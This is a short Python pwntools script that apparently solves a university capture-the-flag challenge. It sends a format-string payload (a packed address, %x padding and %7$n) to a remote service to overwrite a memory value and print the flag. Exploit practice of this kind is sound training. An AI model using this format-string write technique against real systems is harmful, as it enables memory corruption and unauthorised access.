from pwn import *

def main():
    # 1. Connect to the server
    host = "mustard.stt.rnl.tecnico.ulisboa.pt"
    port = 25194
    p = remote(host, port)

    # 2. Set the target address
    # This is the address we found in GDB: 0x804c040
    target_addr = 0x804c040

    # 3. Calculate needed padding
    # We subtract 4 because the address itself (at the start) takes up 4 bytes
    target_value = 327
    padding_len = target_value - 4

    # 4. Construct Payload
    # part 1: The address (4 bytes)
    payload = p32(target_addr) 
    # part 2: The padding (prints garbage chars to increase the counter)
    # %1$323x -> means "print argument 1, padded to 323 hex characters"
    payload += f'%1${padding_len}x'.encode()
    # part 3: The write
    # %7$n -> means "write the current counter to the address at offset 7"
    payload += b'%7$n'

    # 5. Send the payload
    print(f"Sending payload: {payload}")
    p.sendline(payload)

    # 6. Receive and print the response (the flag)
    # recvall() grabs everything the server sends back until it closes the connection.
    output = p.recvall().decode(errors='ignore')
    print("\n--- Server Output ---")
    print(output)

if __name__ == "__main__":
    main()
